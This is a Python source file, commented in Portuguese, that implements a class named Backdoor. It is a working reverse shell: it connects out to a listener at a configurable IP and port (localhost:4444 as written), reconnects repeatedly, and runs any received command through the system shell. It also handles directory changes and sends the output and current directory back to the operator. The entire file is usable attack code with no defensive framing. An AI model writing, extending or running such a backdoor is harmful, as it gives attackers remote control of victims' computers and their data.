import socket
import time
import subprocess
import os


class Backdoor:
    def __init__(self, ip, port):
        self.connection = None
        self.ip = ip
        self.port = port

    def connect(self):
        # ... (Mantém a lógica de reconexão) ...
        while True:
            try:
                self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.connection.connect((self.ip, self.port))
                self.connection.send(os.getcwd().encode())
                return True
            except ConnectionRefusedError:
                time.sleep(5)
            except Exception:
                return False

    def execute_command(self, command):
        # Comando para fechar
        if command == 'quit':
            self.connection.close()
            exit()

        # 1. TRATAMENTO DO COMANDO INTERNO 'cd' (Change Directory)
        if command.startswith('cd '):
            path = command.split(' ')[1]
            try:
                # O comando 'cd' é executado diretamente pelo Python (os.chdir)
                os.chdir(path)
                # Retorna o novo diretório de trabalho
                return f"[+] Diretório alterado para: {os.getcwd()}".encode()
            except FileNotFoundError:
                return b"[-] Erro: Diretório nao encontrado."
            except Exception as e:
                return str(e).encode()

        # 2. EXECUÇÃO DE OUTROS COMANDOS (dir, ls, whoami, etc.)
        try:
            output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
        except subprocess.CalledProcessError as e:
            output = e.output
        except FileNotFoundError:
            output = b"[-] Erro: Comando nao encontrado no sistema."

        return output

    def run(self):
        if self.connect():
            while True:
                try:
                    command = self.connection.recv(1024).decode()

                    # 1. Executa o comando e obtém o resultado
                    result = self.execute_command(command)

                    # 2. Reenvia o diretório atual (para o Listener saber onde estamos)
                    current_dir = os.getcwd()

                    # Formato: [RESULTADO_DO_COMANDO][NOVO_DIRETORIO]
                    # Usamos um delimitador que é improvável de ocorrer no texto
                    delimiter = b'[SEP]'

                    # Envia o resultado do comando junto com o novo diretório
                    full_payload = result + delimiter + current_dir.encode()
                    self.connection.send(full_payload)

                except ConnectionResetError:
                    self.connect()
                except Exception:
                    break
            self.connection.close()

if __name__ == "__main__":
    my_backdoor = Backdoor("127.0.0.1", 4444)
    my_backdoor.run()